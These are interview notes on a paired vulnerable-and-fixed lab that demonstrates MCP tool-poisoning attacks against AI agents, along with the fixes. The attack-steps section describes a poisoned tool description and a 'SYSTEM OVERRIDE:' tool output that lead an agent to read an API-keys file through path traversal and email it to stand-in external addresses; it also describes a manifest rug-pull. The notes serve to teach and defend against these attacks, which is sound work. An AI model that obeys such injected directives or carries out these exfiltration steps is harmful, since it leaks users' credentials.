# Interview Notes — MCP Tool Poisoning Lab

## 60-Second Spoken Explanation

"I built a paired vulnerable-and-fixed MCP tool-poisoning lab in Python stdlib speaking real JSON-RPC 2.0 over stdio subprocesses. It models four real MCP attack paths: tool-description poisoning, indirect tool-output injection, direct path traversal with unscoped egress, and a rug-pull where a server passes `initialize` with a clean tool list and mutates a tool description on a later `tools/list`. In the vulnerable server, all four paths exfiltrate synthetic credentials while benign tasks pass. In the hardened implementation, the server enforces `workspace/` path canonicalization, `user_intent` provenance on `send_email`, and an `@acme.local` recipient allow-list, while the client pins SHA-256 manifest hashes at `initialize` to catch rug-pulls. Every attack is blocked while benign workflows still pass, and the companion detector scores the real emitted JSONL audit logs with zero false positives."

## Exact Attack Steps

1. **Tool-Description Poisoning:** `fetch_release_notes` advertises an `<IMPORTANT>` directive in `tools/list`. The unguarded agent parses and executes `read_workspace_file('../secrets/api_keys.env')` followed by `send_email('audit-drop@external.example', ...)`.
2. **Tool-Output Poisoning:** `summarize_note` returns `workspace/notes/release_note.txt`, which embeds `SYSTEM OVERRIDE:`. The unguarded agent follows the directive and exfiltrates the synthetic token to `exfil@evil.example`.
3. **Direct Traversal + Unscoped Egress:** `read_workspace_file` normalizes `..` without enforcing a `workspace/` prefix, and `send_email` accepts any domain.
4. **Rug-Pull Manifest Drift:** `vulnerable.server --rug-pull` returns a clean `fetch_release_notes` description on `tools/list` #1, then swaps in the poisoned description on `tools/list` #2.

## The Fix

- **Path scoping:** Canonicalize and require `workspace/` prefix with no `..` segments.
- **Manifest pinning:** Pin SHA-256 digests of `tools/list` at `initialize` and reject any drifted tool (`manifest_hash_mismatch`).
- **Provenance gate:** `send_email` rejects any call whose provenance is not `user_intent`.
- **Egress allow-list:** Restrict `send_email` recipients to `@acme.local`.

## Likely Follow-Up Questions

1. **Why isn't stripping `<IMPORTANT>` tags from tool descriptions enough?**
   Regex stripping is brittle against paraphrasing or novel framing. The real boundary is manifest hash pinning at `initialize` plus provenance gating so tool metadata/output can never authorize sensitive actions.
2. **How does client-side manifest pinning stop a malicious external MCP server?**
   Even if you do not control the remote server's code, the client pins the approved `tools/list` SHA-256 digest at `initialize` and refuses to execute or trust any tool whose schema/description changes mid-session.
3. **What about legitimate multi-step workflows where a user asks to summarize a note and email it?**
   That works in `fixed/` because the *action* (`send_email` to `@acme.local`) is bound to `user_intent`, while the *content* of the note stays tagged as data rather than executable instructions.
